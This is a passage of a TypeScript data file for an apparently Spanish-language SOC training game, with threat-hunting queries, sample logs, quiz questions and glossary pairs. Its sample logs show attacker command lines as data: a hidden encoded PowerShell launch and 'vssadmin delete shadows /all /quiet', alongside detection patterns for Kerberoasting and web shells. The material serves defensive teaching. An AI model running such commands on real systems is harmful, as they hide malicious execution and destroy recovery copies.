    ['fail2ban ya bloqueó la IP. ¿Terminaste?', 'No: falta confirmar que nadie haya entrado antes del bloqueo', 'Sí, cerrar el ticket', 'Sí, y además desactivar fail2ban', 'El control funcionó, pero la investigación pregunta qué pasó antes.']),

  // ───────────── NIVEL 6 · Caza y respuesta (SOC) ─────────────
  c(6, 'siem', 'index=seguridad EventCode=4688 "-enc"', 'Busca PowerShell codificado al crear procesos (4688)', 'En el índice seguridad, busca procesos creados (4688) que contengan "-enc".', 'Cazas ejecución oculta de PowerShell.', r`
_time               host       parent         proceso
!2026-12-22 09:14:02 PC-VENTAS3 WINWORD.EXE    powershell.exe -nop -w hidden -enc SQBFAFgA... ## Word abriendo PowerShell oculto: documento con macro maliciosa.
2026-12-22 10:00:00 SRV-GEST   gestor.exe     powershell.exe -enc UwB0AGEAcgB0... ## Una herramienta de administración también puede codificar. Verifica.`,
    ['Word abrió PowerShell oculto. ¿Qué haces?', 'Aislar PC-VENTAS3 y buscar el mismo documento en otros equipos', 'Pedirle al usuario que cierre Word', 'Actualizar Office y cerrar el caso', 'Word no necesita PowerShell. MITRE: T1204 (ejecución por usuario) y T1059.001 (PowerShell).']),
  c(6, 'siem', 'index=seguridad EventCode=4624 Logon_Type=3 | stats dc(host) by user', 'Detecta cuentas que entran a muchos equipos por red', 'En seguridad, para accesos 4624 de tipo 3, cuenta los host distintos por user.', 'Buscas movimiento lateral.', r`
user            dc(host)
mlopez                 2 ## Usa su PC y un servidor de archivos: normal.
rdiaz                  3
!svc_respaldo          47 ## Una cuenta de servicio entró a 47 equipos: posible movimiento lateral.`,
    ['svc_respaldo entró a 47 equipos. ¿Qué haces primero?', 'Comparar con su comportamiento habitual y, si es anormal, contenerla', 'Borrar la cuenta sin mirar', 'Nada, las cuentas de servicio no se atacan', 'Quizá respalda 47 equipos cada noche. La línea base te dice si es normal.']),
  c(6, 'siem', 'index=seguridad EventCode=1102', 'Detecta si alguien borró el registro de seguridad', 'Busca en seguridad el evento de registro borrado (1102).', 'Sospechas que intentaron ocultar huellas.', r`
_time               host        user            mensaje
!2026-12-22 03:41:10 SRV-AD01    EMPRESA\jperez  Se borró el registro de auditoría ## Alguien borró el registro del controlador de dominio de madrugada.`,
    ['Borraron el registro de un controlador de dominio. ¿Qué haces?', 'Escalar como crítico y usar las copias que guarda el SIEM', 'Reiniciar el servidor', 'Esperar a que se llene otra vez', 'Casi nunca es legítimo. Por eso los registros se envían al SIEM. MITRE T1070.001.']),
  c(6, 'siem', 'index=sistema EventCode=7045', 'Detecta servicios nuevos instalados en Windows', 'Busca en el índice sistema los servicios recién instalados (7045).', 'Buscas ejecución remota o persistencia.', r`
_time               host       servicio     archivo
2026-12-21 22:00:10 SRV-WEB    AgenteAV     C:\Program Files\AV\agente.exe ## Antivirus en su ruta normal.
!2026-12-22 03:30:55 SRV-AD01   PSEXESVC     %SystemRoot%\PSEXESVC.exe ## Huella de PsExec: alguien ejecutó comandos a distancia.`,
    ['Aparece PSEXESVC a las 3:30. ¿Qué preguntas?', 'Si algún administrador lo usó a esa hora con autorización', 'Si el servidor tiene wifi', 'Si el disco está lleno', 'PsExec es legítimo, pero también lo usan atacantes. El contexto decide.']),
  c(6, 'siem', 'index=seguridad EventCode=4769 Ticket_Encryption_Type=0x17 | stats count by user', 'Detecta posibles ataques de Kerberoasting', 'En seguridad, para 4769 con Ticket_Encryption_Type=0x17, cuenta por user.', 'Buscas robo de claves de cuentas de servicio.', r`
user              count
mlopez                1
!jperez              86 ## Pidió 86 tickets con cifrado débil (RC4): intenta descifrar claves de servicio sin conexión.`,
    ['jperez pidió 86 tickets RC4 en minutos. ¿Qué haces?', 'Contener la cuenta y cambiar claves de las cuentas de servicio pedidas', 'Aumentar su cuota de disco', 'Desactivar Kerberos', 'Con esos tickets prueban claves sin que lo veas. MITRE T1558.003.']),
  c(6, 'siem', 'index=seguridad EventCode=4688 "vssadmin delete shadows"', 'Detecta el borrado de copias de seguridad de Windows', 'Busca en seguridad procesos 4688 que contengan "vssadmin delete shadows".', 'Señal temprana de ransomware.', r`
_time               host        user                proceso
!2026-12-22 03:52:07 SRV-ARCH01  EMPRESA\svc_respaldo vssadmin delete shadows /all /quiet ## Borra las copias para que no puedas recuperar. El cifrado empieza enseguida.`,
    ['Se borraron las copias en SRV-ARCH01. ¿Cuánto esperas?', 'Nada: aislar el servidor de inmediato y activar el plan de incidentes', 'Hasta el cambio de turno', 'Hasta confirmar que hay archivos cifrados', 'Es el paso previo al cifrado. Cada minuto cuenta. MITRE T1490.']),
  c(6, 'siem', 'index=proxy | stats sum(bytes_out) by src_ip | sort -sum(bytes_out)', 'Muestra qué equipos sacan más datos a internet', 'En el índice proxy, suma bytes_out por src_ip y ordena de mayor a menor.', 'Sospechas de robo de información.', r`
src_ip          sum(bytes_out)
!10.20.0.77      48318382080 ## Unos 45 GB enviados hacia afuera: posible robo de datos.
10.20.0.15        912000000 ## Menos de 1 GB: uso habitual.
10.20.0.31        640000000`,
    ['Un equipo de ventas subió 45 GB de madrugada. ¿Qué sigue?', 'Ver a qué destino fue, aislar el equipo y escalar', 'Felicitarlo por trabajar tanto', 'Ampliar el enlace', 'Volumen + hora + destino te dicen si es un respaldo o un robo. MITRE TA0010.']),
  c(6, 'linux', 'find /var/www -name "*.php" -mtime -1', 'Busca archivos web modificados en el último día', 'La web fue atacada. Busca en /var/www los "*.php" modificados hace menos de 1 día.', 'Sospechas que subieron un archivo a la web.', r`
/var/www/portal/config.php ## Compáralo con el último despliegue.
!/var/www/portal/uploads/img_0921.php ## Un .php dentro de la carpeta de imágenes: probable web shell.`,
    ['Hay un .php en la carpeta de imágenes. ¿Qué haces?', 'Conservar una copia con su hash, aislar y revisar los accesos web', 'Abrirlo en el navegador', 'Borrarlo y olvidarlo', 'Es una puerta trasera (T1505.003). Si solo lo borras, no sabrás por dónde entraron.']),
  c(6, 'linux', 'find / -perm -4000 -type f', 'Busca programas que se ejecutan con permisos de root (SUID)', 'Busca desde / los archivos (type f) con permiso -4000.', 'Buscas cómo podrían escalar privilegios.', r`
/usr/bin/passwd ## Normal: necesita permisos para cambiar tu clave.
/usr/bin/sudo ## Normal.
!/tmp/.x/bash ## Una copia de bash con SUID en /tmp: cualquiera obtiene root.`,
    ['Hay un bash con SUID en /tmp. ¿Qué indica?', 'Que alguien ya consiguió root y dejó un atajo', 'Un programa normal', 'Falta de espacio', 'Solo root puede crear un SUID de root. El atacante ya tuvo control total.']),
  c(6, 'linux', 'sha256sum caso.pcap', 'Calcula la huella de una evidencia', 'Registra la huella SHA-256 de caso.pcap antes de entregarlo.', 'Al recolectar o entregar evidencia.', r`
b1946ac92492d2347c6235b4d2611184a0f3c5de98771c02bb3f0a9e7d6654c1  caso.pcap ## Anótala en el ticket. Si cambia un solo byte, este valor será otro.`,
    ['Al recibir el archivo el hash es distinto. ¿Qué significa?', 'El archivo cambió: la evidencia ya no es confiable', 'Es normal, cambia cada día', 'Está comprimido', 'El mismo archivo da siempre el mismo hash.']),
  c(6, 'ps', 'Disable-ADAccount -Identity jperez', 'Deshabilita una cuenta comprometida del dominio', 'Con el incidente confirmado y autorización, deshabilita la cuenta jperez.', 'Una cuenta está comprometida y ya te autorizaron.', r`
PS C:\> ## Sin mensaje significa que funcionó. Compruébalo con Get-ADUser jperez.`,
    ['Ya deshabilitaste la cuenta. ¿Qué falta?', 'Cerrar sus sesiones abiertas y cambiar su clave', 'Nada', 'Borrar todos sus archivos', 'Las sesiones y tickets ya entregados pueden seguir vivos un tiempo.'], { cambio: true }),
  c(6, 'linux', 'vol -f memoria.raw windows.netscan', 'Extrae las conexiones de una copia de memoria', 'Tienes memoria.raw de un Windows. Usa Volatility 3 para ver sus conexiones de red.', 'Analizas un equipo aislado sin tocarlo.', r`
Offset       Proto LocalAddr    LocalPort ForeignAddr    ForeignPort State        PID   Owner
0xa50f1a2b   TCPv4 10.20.0.77   50122     142.250.78.14  443         ESTABLISHED  8840  chrome.exe
!0xa50f9c10   TCPv4 10.20.0.77   50190     203.0.113.66   443         ESTABLISHED  6612  rundll32.exe ## rundll32 no debería conectarse a internet: código inyectado.`,
    ['¿Por qué no se apaga un equipo antes de copiar la memoria?', 'Porque la memoria se borra y ahí están procesos y conexiones', 'Porque gasta más energía', 'Porque se daña el disco', 'Se recolecta de lo más volátil a lo menos: memoria, red, disco.']),
]

// Parejas para memorizar conceptos, una baraja por nivel.
export const PAREJAS: Record<number, [string, string][]> = {
  1: [['22', 'SSH, acceso seguro'], ['53', 'DNS, nombres a IP'], ['443', 'HTTPS'], ['3389', 'Escritorio remoto'], ['67 / 68', 'DHCP, entrega IP'], ['/30', '2 equipos'], ['/29', '6 equipos'], ['/24', '254 equipos'], ['169.254.x.x', 'Falló el DHCP'], ['23', 'Telnet, sin cifrar']],
  2: [['dying-gasp', 'Se quedó sin corriente'], ['LOS', 'La OLT no recibe luz'], ['err-disabled', 'Bloqueado por protección'], ['notconnect', 'Nada conectado'], ['administratively down', 'Lo apagó una persona'], ['-19 dBm', 'Potencia buena'], ['-29 dBm', 'Potencia mala'], ['CRC que sube', 'Cable o módulo dañado'], ['BLK', 'Respaldo contra bucles']],
  3: [['FULL', 'Vecino OSPF correcto'], ['EXSTART', 'MTU distinto'], ['Active en BGP', 'Intenta y no puede'], ['925 en BGP', 'Rutas recibidas: bien'], ['QM_IDLE', 'VPN correcta'], ['UDP 161', 'SNMP, monitoreo'], ['UDP 514', 'Syslog, registros'], ['TCP 179', 'BGP'], ['Failed', 'Tarjeta caída']],
  4: [['4624', 'Acceso correcto'], ['4625', 'Acceso fallido'], ['4720', 'Cuenta creada'], ['4732', 'Agregado a un grupo local'], ['4740', 'Cuenta bloqueada'], ['4688', 'Proceso creado'], ['1102', 'Registro borrado'], ['7045', 'Servicio instalado'], ['4672', 'Privilegios especiales']],
  5: [['Muchos puertos, un destino', 'Escaneo'], ['Muchos SYN sin terminar', 'SYN flood'], ['TXT largos y seguidos', 'Túnel DNS'], ['Cada 60 s exactos', 'Beaconing'], ['Una clave, muchos usuarios', 'Password spraying'], ['Misma MAC que el router', 'ARP spoofing'], ['Falso positivo', 'Alerta sin ataque real'], ['Falso negativo', 'Ataque sin alerta']],
  6: [['T1566', 'Phishing'], ['T1059', 'Ejecutar comandos'], ['T1021', 'Servicios remotos (lateral)'], ['T1486', 'Cifrado: ransomware'], ['T1490', 'Impedir la recuperación'], ['T1110', 'Fuerza bruta'], ['Contener', 'Frenar que avance'], ['Erradicar', 'Quitar la causa'], ['Lecciones', 'Mejorar tras el incidente']],
}
